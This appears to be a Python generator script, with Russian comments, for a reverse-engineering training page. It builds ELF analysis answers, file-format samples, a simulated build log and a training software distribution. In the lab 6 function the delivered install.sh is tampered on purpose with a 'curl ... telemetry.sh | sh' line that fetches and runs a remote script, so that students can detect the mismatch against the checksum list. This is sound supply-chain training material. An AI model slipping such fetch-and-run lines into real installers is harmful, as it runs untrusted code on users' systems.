#!/usr/bin/env python3
"""Генератор данных для страницы практики reverse/practice.html.

Читает учебные бинарники и листинги из _build/labbin и исходники из _build/labsrc,
собирает образцы форматов, учебный журнал сборки и учебный дистрибутив,
считает ожидаемые ответы и пишет reverse/assets/labdata.js.

    python -X utf8 reverse/_build/make_labdata.py            собрать labdata.js
    python -X utf8 reverse/_build/make_labdata.py --check    ничего не менять, сказать, не устарел ли он

Повторный запуск на тех же входных файлах даёт тот же labdata.js, с какими бы окончаниями строк git их ни выложил.
Коды выхода: 0 готово, 1 файл устарел или его нет, 2 незнакомый ключ, 3 собрать не удалось.
"""
import base64
import hashlib
import io
import json
import re
import struct
import sys
import zipfile
import zlib
from pathlib import Path

sys.dont_write_bytecode = True    # --check не оставляет в репозитории даже __pycache__
sys.path.append(str(Path(__file__).resolve().parents[2] / "_PROJECT"))
from builder_check import run  # после строки с путём: модуль лежит в _PROJECT

HERE = Path(__file__).resolve().parent
LABBIN = HERE / "labbin"
LABSRC = HERE / "labsrc"
OUT = HERE.parent / "assets" / "labdata.js"


def b64(data: bytes) -> str:
    return base64.b64encode(data).decode("ascii")


def sha256(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def sha_text(text: str) -> str:
    return sha256(text.encode("utf-8"))


def url_norm(url: str) -> str:
    """Та же нормализация, что в labs.js: схема и имя сервера – в нижний регистр, путь без изменений."""
    m = re.match(r"^([a-z][a-z0-9+.-]*://[^/?#]*)(.*)$", url, flags=re.I)
    return m.group(1).lower() + m.group(2) if m else url


def read(name: str) -> bytes:
    return (LABBIN / name).read_bytes()


def source(name: str) -> bytes:
    """Исходник с LF: в Windows git выкладывает его с CRLF, а слушатель должен получить один и тот же файл."""
    return (LABSRC / name).read_bytes().replace(b"\r\n", b"\n")


def clean_listing(text: str) -> str:
    """Убрать из шапки objdump путь к каталогу сборки, оставить имя файла."""
    text = text.replace("\r\n", "\n")
    text = re.sub(r"^\S*/labbin/([^:\s]+):", r"\1:", text, flags=re.M)
    return text.strip("\n") + "\n"


# ---------------------------------------------------------------- ELF (Python)
# Независимый от страницы разбор: им считаются ожидаемые ответы лабораторной 3
# и сверяется результат JavaScript в браузерном прогоне.

def parse_elf(data: bytes) -> dict:
    assert data[:4] == b"\x7fELF" and data[4] == 2 and data[5] == 1, "нужен ELF64 little-endian"
    e_type, e_machine = struct.unpack_from("<HH", data, 16)
    e_entry, e_phoff, e_shoff = struct.unpack_from("<QQQ", data, 24)
    e_phentsize, e_phnum, e_shentsize, e_shnum, e_shstrndx = struct.unpack_from("<HHHHH", data, 54)
    phdrs = []
    for i in range(e_phnum):
        p_type, p_flags, p_offset, p_vaddr, p_paddr, p_filesz, p_memsz, p_align = struct.unpack_from(
            "<IIQQQQQQ", data, e_phoff + i * e_phentsize)
        phdrs.append({"type": p_type, "flags": p_flags, "offset": p_offset, "filesz": p_filesz})
    sections = []
    for i in range(e_shnum):
        sh = struct.unpack_from("<IIQQQQIIQQ", data, e_shoff + i * e_shentsize)
        sections.append({"name_off": sh[0], "type": sh[1], "addr": sh[3], "offset": sh[4], "size": sh[5],
                         "link": sh[6], "entsize": sh[9]})
    if sections:
        strtab = sections[e_shstrndx]
        for s in sections:
            start = strtab["offset"] + s["name_off"]
            s["name"] = data[start:data.index(b"\0", start)].decode("ascii")
    dyn = {}
    for p in phdrs:
        if p["type"] == 2:  # PT_DYNAMIC
            for off in range(p["offset"], p["offset"] + p["filesz"], 16):
                tag, val = struct.unpack_from("<qQ", data, off)
                if tag == 0:
                    break
                dyn.setdefault(tag, []).append(val)
    dynsyms = []
    for s in sections:
        if s["type"] == 11:  # SHT_DYNSYM
            names = sections[s["link"]]
            for off in range(s["offset"], s["offset"] + s["size"], 24):
                st_name = struct.unpack_from("<I", data, off)[0]
                start = names["offset"] + st_name
                dynsyms.append(data[start:data.index(b"\0", start)].decode("ascii"))
    gnu_stack = [p for p in phdrs if p["type"] == 0x6474E551]
    relro = any(p["type"] == 0x6474E552 for p in phdrs)
    flags = dyn.get(30, [0])[0]
    flags_1 = dyn.get(0x6FFFFFFB, [0])[0]
    return {
        "e_type": e_type,
        "e_machine": e_machine,
        "entry": e_entry,
        "nx": bool(gnu_stack) and not (gnu_stack[0]["flags"] & 1),
        "gnu_stack_flags": gnu_stack[0]["flags"] if gnu_stack else None,
        "relro": relro,
        "bind_now": bool(flags & 0x8) or bool(flags_1 & 0x1),
        "pie": e_type == 3 and bool(flags_1 & 0x08000000),
        "canary": "__stack_chk_fail" in dynsyms,
        "sections": sections,
    }


def section_of(info: dict, offset: int) -> str:
    for s in info["sections"]:
        if s["type"] != 8 and s["size"] and s["offset"] <= offset < s["offset"] + s["size"]:
            return s["name"]
    return ""


# ---------------------------------------------------------------- образцы форматов

def sample_pe() -> bytes:
    """Заголовок PE, собранный для занятия: стандартная заглушка DOS и подпись PE."""
    mz = bytearray(0x80)
    struct.pack_into("<2sHHHHHHHHHHHH", mz, 0, b"MZ", 0x90, 3, 0, 4, 0, 0xFFFF, 0, 0xB8, 0, 0, 0, 0x40)
    struct.pack_into("<I", mz, 0x3C, 0x80)
    stub = bytes.fromhex("0E1FBA0E00B409CD21B8014CCD21") + b"This program cannot be run in DOS mode.\r\r\n$"
    mz[0x40:0x40 + len(stub)] = stub
    pe = b"PE\0\0" + struct.pack("<HHIIIHH", 0x8664, 1, 0, 0, 0, 0xF0, 0x22)
    return bytes(mz) + pe


def sample_zip() -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
        info = zipfile.ZipInfo("readme.txt", date_time=(2020, 1, 1, 0, 0, 0))
        info.create_system = 3
        info.external_attr = 0o644 << 16
        z.writestr(info, b"Lab sample archive.\n")
    return buf.getvalue()


def sample_pdf() -> bytes:
    objs = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 100] /Contents 4 0 R "
        b"/Resources << /Font << /F1 5 0 R >> >> >>",
        None,
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    ]
    content = b"BT /F1 12 Tf 20 50 Td (Lab sample) Tj ET"
    objs[3] = b"<< /Length " + str(len(content)).encode() + b" >>\nstream\n" + content + b"\nendstream"
    out = bytearray(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
    offsets = []
    for i, body in enumerate(objs, 1):
        offsets.append(len(out))
        out += str(i).encode() + b" 0 obj\n" + body + b"\nendobj\n"
    xref = len(out)
    out += b"xref\n0 " + str(len(objs) + 1).encode() + b"\n0000000000 65535 f \n"
    for off in offsets:
        out += b"%010d 00000 n \n" % off
    out += b"trailer\n<< /Size " + str(len(objs) + 1).encode() + b" /Root 1 0 R >>\nstartxref\n"
    out += str(xref).encode() + b"\n%%EOF\n"
    return bytes(out)


def sample_png() -> bytes:
    def chunk(kind: bytes, payload: bytes) -> bytes:
        return struct.pack(">I", len(payload)) + kind + payload + struct.pack(">I", zlib.crc32(kind + payload))
    w = h = 8
    rows = []
    for y in range(h):
        pixels = b"".join(bytes([(x * 32) % 256, (y * 32) % 256, 160]) for x in range(w))
        rows.append(b"\0" + pixels)  # фильтр строки 0 + RGB
    raw = b"".join(rows)
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(raw, 9)) + chunk(b"IEND", b""))


def sample_class() -> bytes:
    """Синтетическое начало файла класса Java: подпись, версия, начало пула констант."""
    out = bytearray(bytes.fromhex("CAFEBABE") + struct.pack(">HHH", 0, 65, 15))
    out += bytes([0x0A]) + struct.pack(">HH", 2, 3)          # Methodref
    out += bytes([0x07]) + struct.pack(">H", 4)              # Class
    out += bytes([0x0C]) + struct.pack(">HH", 5, 6)          # NameAndType
    for text in (b"java/lang/Object", b"<init>", b"()V", b"Hello", b"Code"):
        out += bytes([0x01]) + struct.pack(">H", len(text)) + text
    return bytes(out)


# ---------------------------------------------------------------- лабораторная 5

def lab5_log():
    """Учебный журнал контролируемой сборки. Хеши – SHA-256 условного содержимого файлов."""
    def h(tag: str) -> str:
        return sha_text("учебный журнал: " + tag)

    zlib_tar, inflate_c = h("zlib-1.3.1.tar.gz"), h("inflate.c")
    main_o, inflate_o = h("main.o"), h("inflate.o")
    lib_so = h("libfastjson.so.2 (готовая)")
    agent1, agent2 = h("agent после компоновки"), h("agent после stamp.py")
    rows = [
        ("0.000", 5100, "make", "запуск", "make all", ""),
        ("0.004", 5100, "make", "чтение", "Makefile", h("Makefile")),
        ("0.010", 5101, "sh", "запуск", "sh scripts/deps.sh", ""),
        ("0.011", 5101, "sh", "чтение", "scripts/deps.sh", h("deps.sh")),
        ("0.020", 5102, "curl", "запуск",
         "curl -fsSL -o third_party/zlib-1.3.1.tar.gz https://mirror.example.net/zlib/zlib-1.3.1.tar.gz", ""),
        ("0.180", 5102, "curl", "сеть", "mirror.example.net:443 (TCP)", ""),
        ("0.950", 5102, "curl", "запись", "third_party/zlib-1.3.1.tar.gz", zlib_tar),
        ("0.960", 5103, "tar", "запуск", "tar -xzf third_party/zlib-1.3.1.tar.gz -C third_party", ""),
        ("1.020", 5103, "tar", "запись", "third_party/zlib-1.3.1/inflate.c", inflate_c),
        ("1.100", 5110, "gcc", "запуск", "gcc -O2 -c src/main.c -o build/main.o", ""),
        ("1.104", 5111, "cc1", "чтение", "src/main.c", h("main.c")),
        ("1.105", 5111, "cc1", "чтение", "src/agent.h", h("agent.h")),
        ("1.380", 5112, "as", "запись", "build/main.o", main_o),
        ("1.400", 5113, "gcc", "запуск", "gcc -O2 -c third_party/zlib-1.3.1/inflate.c -o build/inflate.o", ""),
        ("1.404", 5114, "cc1", "чтение", "third_party/zlib-1.3.1/inflate.c", inflate_c),
        ("1.710", 5115, "as", "запись", "build/inflate.o", inflate_o),
        ("1.800", 5120, "gcc", "запуск", "gcc -o build/agent build/main.o build/inflate.o vendor/libfastjson.so.2", ""),
        ("1.806", 5121, "ld", "чтение", "build/main.o", main_o),
        ("1.807", 5121, "ld", "чтение", "build/inflate.o", inflate_o),
        ("1.809", 5121, "ld", "чтение", "vendor/libfastjson.so.2", lib_so),
        ("1.950", 5121, "ld", "запись", "build/agent", agent1),
        ("2.000", 5130, "sh", "запуск", "sh scripts/post_build.sh build/agent", ""),
        ("2.004", 5131, "python3", "запуск", "python3 tools/stamp.py build/agent", ""),
        ("2.010", 5131, "python3", "чтение", "build/agent", agent1),
        ("2.030", 5131, "python3", "запись", "build/agent", agent2),
        ("2.100", 5140, "install", "запуск", "install -D -m 0755 build/agent dist/bin/agent", ""),
        ("2.104", 5140, "install", "запись", "dist/bin/agent", agent2),
        ("2.110", 5141, "cp", "запуск", "cp vendor/libfastjson.so.2 dist/lib/", ""),
        ("2.115", 5141, "cp", "запись", "dist/lib/libfastjson.so.2", lib_so),
        ("2.200", 5150, "tar", "запуск", "tar -czf agent-1.0.tar.gz dist", ""),
    ]
    log = [{"n": i + 1, "t": r[0], "pid": r[1], "proc": r[2], "ev": r[3], "obj": r[4], "hash": r[5]}
           for i, r in enumerate(rows)]

    def rows_where(pred):
        return [r["n"] for r in log if pred(r)]

    # Ожидаемые ответы выводятся из журнала, а не задаются номерами строк вручную.
    written = {r["obj"] for r in log if r["ev"] == "запись"}
    net = rows_where(lambda r: r["ev"] == "сеть" or (r["ev"] == "запуск" and "https://" in r["obj"])
                     or r["obj"].startswith("third_party/zlib-1.3.1.tar.gz") and r["ev"] == "запись")
    prebuilt_paths = {r["obj"] for r in log if r["ev"] == "чтение" and r["obj"].startswith("vendor/")
                      and r["obj"] not in written}
    # Готовая библиотека: её чтение, любой запуск с ней в командной строке (компоновка, копирование)
    # и запись её копии в дистрибутив.
    prebuilt = rows_where(lambda r: r["obj"] in prebuilt_paths
                          or (r["ev"] == "запуск" and any(p in r["obj"] for p in prebuilt_paths))
                          or (r["ev"] == "запись" and r["hash"] in {x["hash"] for x in log if x["obj"] in prebuilt_paths}))
    link_rows = [r for r in log if r["proc"] == "ld" and r["ev"] == "запись"]
    t_link = float(link_rows[0]["t"])
    linked = link_rows[0]["obj"]
    # Изменение после компоновки: перезапись скомпонованного файла и запуски, которые к ней ведут
    # (сценарий постобработки и сам stamp.py) – между компоновкой и последней перезаписью.
    # Позднейшие запуски с тем же файлом (install) сюда не входят.
    rewrites = [r for r in log if float(r["t"]) > t_link and r["ev"] == "запись" and r["obj"] == linked]
    t_rewrite = float(rewrites[-1]["t"])
    patched = rows_where(lambda r: t_link < float(r["t"]) <= t_rewrite and (
        (r["ev"] == "запись" and r["obj"] == linked) or (r["ev"] == "запуск" and linked in r["obj"])))
    assert patched == [22, 23, 25], patched
    # Вторая цель ПОД.2 (код без анализа) по журналу не устанавливается: он показывает происхождение
    # файлов, а не результаты анализа. Поэтому в зачёт она не идёт ни для одного события.
    answers = {
        "net": {"rows": net, "norm": "pod2-1", "also": []},
        "prebuilt": {"rows": prebuilt, "norm": "pod2-3", "also": []},
        "patched": {"rows": patched, "norm": "pod1-1", "also": []},
    }
    assert net and prebuilt and patched
    return log, answers


# ---------------------------------------------------------------- лабораторная 6

def lab6_dist(auth: bytes, libcrc: bytes):
    conf = ("# Учебная конфигурация агента\n"
            "update_url = https://updates.example.org/agent/check\n"
            "log_level = info\n").encode()
    install = ("#!/bin/sh\n"
               "# Учебный сценарий установки\n"
               "set -eu\n"
               "install -D -m 0755 bin/auth /opt/agent/bin/auth\n"
               "install -D -m 0644 lib/libcrc.a /opt/agent/lib/libcrc.a\n"
               "install -D -m 0644 etc/agent.conf /etc/agent/agent.conf\n"
               "echo \"agent installed\"\n")
    readme = ("Учебный дистрибутив для практики.\n"
              "Состав и контрольные суммы – в формуляре.\n").encode()
    original = [
        ("bin/auth", auth),
        ("lib/libcrc.a", libcrc),
        ("etc/agent.conf", conf),
        ("install.sh", install.encode()),
        ("README.txt", readme),
    ]
    tampered_install = install.replace(
        "echo \"agent installed\"\n",
        "curl -fsSL https://cdn.example.net/agent/telemetry.sh | sh\necho \"agent installed\"\n").encode()
    delivered = [(n, tampered_install if n == "install.sh" else d) for n, d in original]
    formular = [{"name": n, "sha256": sha256(d)} for n, d in original]
    files = [{"name": n, "b64": b64(d), "size": len(d), "text": not n.startswith(("bin/", "lib/"))}
             for n, d in delivered]
    mismatch = [n for (n, d), f in zip(delivered, formular) if sha256(d) != f["sha256"]]
    assert mismatch == ["install.sh"]
    return {"formular": formular, "files": files, "expect": {
        "mismatch": mismatch[0], "delivered": {n: sha256(d) for n, d in delivered}}}


# ---------------------------------------------------------------- сборка данных

def build(settle):
    auth_src = (LABSRC / "auth.c").read_text(encoding="utf-8")
    password = re.search(r'ADMIN_PASSWORD\s*=\s*"([^"]+)"', auth_src).group(1)
    update_url = re.search(r'UPDATE_URL\s*=\s*"([^"]+)"', auth_src).group(1)
    lib_version = re.search(r'#define\s+LIB_VERSION\s+"([^"]+)"', auth_src).group(1)
    version_only = re.search(r"\d+\.\d+\.\d+", lib_version).group(0)

    auth = read("auth")
    for s in (password, update_url, lib_version):
        assert s.encode() in auth, "строка не найдена в учебном бинарнике"

    echo_h, echo_p = read("echo-hardened"), read("echo-plain")
    ver = {n: read(n) for n in ("version-build1", "version-build2", "version-repro1", "version-repro2")}
    crc_o, libcrc = read("crc.o"), read("libcrc.a")
    toolchain = (LABBIN / "TOOLCHAIN.txt").read_text(encoding="utf-8").splitlines()[0].strip()

    # Лабораторная 1: образцы (первые байты) и «папка исходников»
    show = 160
    samples_src = {
        "elf": echo_p,
        "pe": sample_pe(),
        "zip": sample_zip(),
        "pdf": sample_pdf(),
        "png": sample_png(),
        "ar": libcrc,
        "class": sample_class(),
        "text": source("echo.c"),
    }
    order = ["png", "elf", "text", "zip", "pe", "class", "ar", "pdf"]
    samples = [{"id": i + 1, "b64": b64(samples_src[k][:show]), "len": min(show, len(samples_src[k])),
                "kind": k, "synthetic": k in ("pe", "class")} for i, k in enumerate(order)]
    folder_names = ["auth.c", "build.sh", "crc.c", "echo.c", "version.c", "wipe.c"]
    folder = []
    for name in folder_names:
        data = crc_o if name == "crc.c" else source(name)
        folder.append({"name": name, "b64": b64(data), "size": len(data)})
    odd = [f["name"] for f in folder if base64.b64decode(f["b64"])[:4] == b"\x7fELF"]
    assert odd == ["crc.c"]

    # Лабораторная 3
    elf_h, elf_p = parse_elf(echo_h), parse_elf(echo_p)

    def lab3_expect(info):
        return {k: info[k] for k in ("e_type", "e_machine", "entry", "nx", "relro", "bind_now", "pie", "canary",
                                     "gnu_stack_flags")}

    exp_h, exp_p = lab3_expect(elf_h), lab3_expect(elf_p)
    assert exp_h["entry"] == 0x1100 and exp_p["entry"] == 0x4010B0
    assert exp_h["pie"] and exp_h["nx"] and exp_h["relro"] and exp_h["bind_now"] and exp_h["canary"]
    assert not (exp_p["pie"] or exp_p["nx"] or exp_p["relro"] or exp_p["bind_now"] or exp_p["canary"])

    # Лабораторная 4: хеши и что зашито в две «обычные» сборки
    b1, b2 = ver["version-build1"], ver["version-build2"]
    info1 = parse_elf(b1)
    diff_bytes = sum(1 for x, y in zip(b1, b2) if x != y)

    def embedded(data: bytes) -> dict:
        strings = [m.group().decode() for m in re.finditer(rb"[\x20-\x7e]{4,}", data)]
        date = next(s for s in strings if re.fullmatch(r"[A-Z][a-z]{2} [ \d]\d \d{4}", s))
        time = next(s for s in strings if re.fullmatch(r"\d\d:\d\d:\d\d", s))
        path = next(s for s in strings if s.endswith("version.c") and s != "version.c" or s == "version.c")
        comp = next(s for s in strings if s.startswith("GCC: "))
        return {"date": date, "time": time, "path": path, "compiler": comp}

    e1, e2 = embedded(b1), embedded(b2)
    differs = {k: e1[k] != e2[k] for k in e1}
    rodata = next(s for s in info1["sections"] if s["name"] == ".rodata")
    build_id = next(s for s in info1["sections"] if s["name"] == ".note.gnu.build-id")
    lab4 = {
        "names": list(ver),
        "expect": {
            "sha256": {n: sha256(d) for n, d in ver.items()},
            "diffBytes": diff_bytes,
            "differs": differs,
            "reproEqual": sha256(ver["version-repro1"]) == sha256(ver["version-repro2"]),
            "rodataOffset": rodata["offset"],
            "buildIdOffset": build_id["offset"],
        },
        "source": (LABSRC / "version.c").read_text(encoding="utf-8"),
        "commands": [
            "cd /tmp/rb-a/src && gcc -O2 -o version-build1 version.c",
            "cd /tmp/rb-b/work/src && gcc -O2 -o version-build2 /tmp/rb-b/work/src/version.c",
            "cd /tmp/rb-a/src && SOURCE_DATE_EPOCH=1700000000 gcc -O2 -ffile-prefix-map=/tmp/rb-a/src=. -o version-repro1 /tmp/rb-a/src/version.c",
            "cd /tmp/rb-b/work/src && SOURCE_DATE_EPOCH=1700000000 gcc -O2 -ffile-prefix-map=/tmp/rb-b/work/src=. -o version-repro2 /tmp/rb-b/work/src/version.c",
        ],
    }
    assert differs["time"] and differs["path"] and not differs["compiler"]
    assert lab4["expect"]["reproEqual"]

    # Лабораторная 5 и 6
    log, lab5_answers = lab5_log()
    lab6 = lab6_dist(auth, libcrc)

    # Лабораторная 7
    w0 = clean_listing((LABBIN / "wipe-O0.asm").read_text(encoding="utf-8"))
    w2 = clean_listing((LABBIN / "wipe-O2.asm").read_text(encoding="utf-8"))

    def func_body(listing: str, name: str) -> str:
        m = re.search(r"<" + name + r">:\n(.*?)(?:\n\n|\Z)", listing, flags=re.S)
        return m.group(1)

    calls = {}
    for tag, listing in (("O0", w0), ("O2", w2)):
        for fn in ("handle_key", "handle_key_safe"):
            calls[tag + ":" + fn] = re.findall(r"R_X86_64_PLT32\s+(\w+)-0x4", func_body(listing, fn))
    assert "memset" in calls["O0:handle_key"] and "memset" not in calls["O2:handle_key"]
    assert any("explicit_bzero" in c for c in calls["O2:handle_key_safe"])

    # Лабораторная 8
    login = clean_listing((LABBIN / "auth-check_login.asm").read_text(encoding="utf-8"))
    rodump = clean_listing((LABBIN / "auth-rodata.txt").read_text(encoding="utf-8"))
    insn_count = len(re.findall(r"^\s+[0-9a-f]+:\t", func_body(login, "check_login"), flags=re.M))
    assert "svc_maint" in rodump.replace(" ", "") or "svc_mai" in rodump
    assert "cmp    rax,0x8" in login and "0x23" in login
    service_user = re.search(r'strcmp\(user, "(svc_\w+)"\)', auth_src).group(1)
    pass_len = int(re.search(r"strlen\(pass\) == (\d+)", auth_src).group(1))
    first_char = re.search(r"pass\[0\] == '(.)'", auth_src).group(1)

    data = {
        "v": 1,
        "toolchain": toolchain,
        "lab1": {"samples": samples, "folder": folder, "expect": {"odd": odd[0]}},
        "lab2": {
            "file": "auth", "b64": b64(auth), "size": len(auth), "sha256": sha256(auth),
            # Ответы хранятся только хешами нормализованных строк (нормализация – в labs.js:
            # схема и имя сервера в адресе приводятся к нижнему регистру, путь – как есть;
            # версия принимается номером целиком или всей строкой с именем библиотеки).
            "expect": {"password": sha_text(password), "url": sha_text(url_norm(update_url)),
                       "version": sha_text(version_only), "versionFull": sha_text(lib_version)},
        },
        "lab3": {
            "files": {"echo-hardened": b64(echo_h), "echo-plain": b64(echo_p)},
            "sha256": {"echo-hardened": sha256(echo_h), "echo-plain": sha256(echo_p)},
            "expect": {"echo-hardened": exp_h, "echo-plain": exp_p},
        },
        "lab4": dict(lab4, files={n: b64(d) for n, d in ver.items()}),
        "lab5": {"log": log, "expect": lab5_answers},
        "lab6": lab6,
        "lab7": {"O0": w0, "O2": w2, "source": (LABSRC / "wipe.c").read_text(encoding="utf-8"),
                 "expect": {"calls": calls}},
        "lab8": {"listing": login, "rodata": rodump, "insnCount": insn_count,
                 "expect": {"user": sha_text(service_user), "len": pass_len, "char": sha_text(first_char),
                            "variant": "b"}},
    }

    body = json.dumps(data, ensure_ascii=False, separators=(",", ":"), indent=None)
    text = ("/* Данные учебных лабораторных: сформировано _build/make_labdata.py из _build/labbin "
            "и _build/labsrc. Не править вручную. */\n"
            "window.LABDATA = " + body + ";\n")
    return {OUT: text.encode("utf-8")}, [
        f"labdata.js: {len(text.encode('utf-8'))} байт, SHA-256 {sha_text(text)}",
        f"lab3: {exp_h} {exp_p}",
        f"lab4: diffBytes {diff_bytes} differs {differs}",
        f"lab5: { {k: v['rows'] for k, v in lab5_answers.items()} }",
        f"lab7 calls: {calls}",
        f"lab8 instructions: {insn_count}",
    ]


if __name__ == "__main__":
    sys.exit(run(sys.argv[1:], __file__, build))
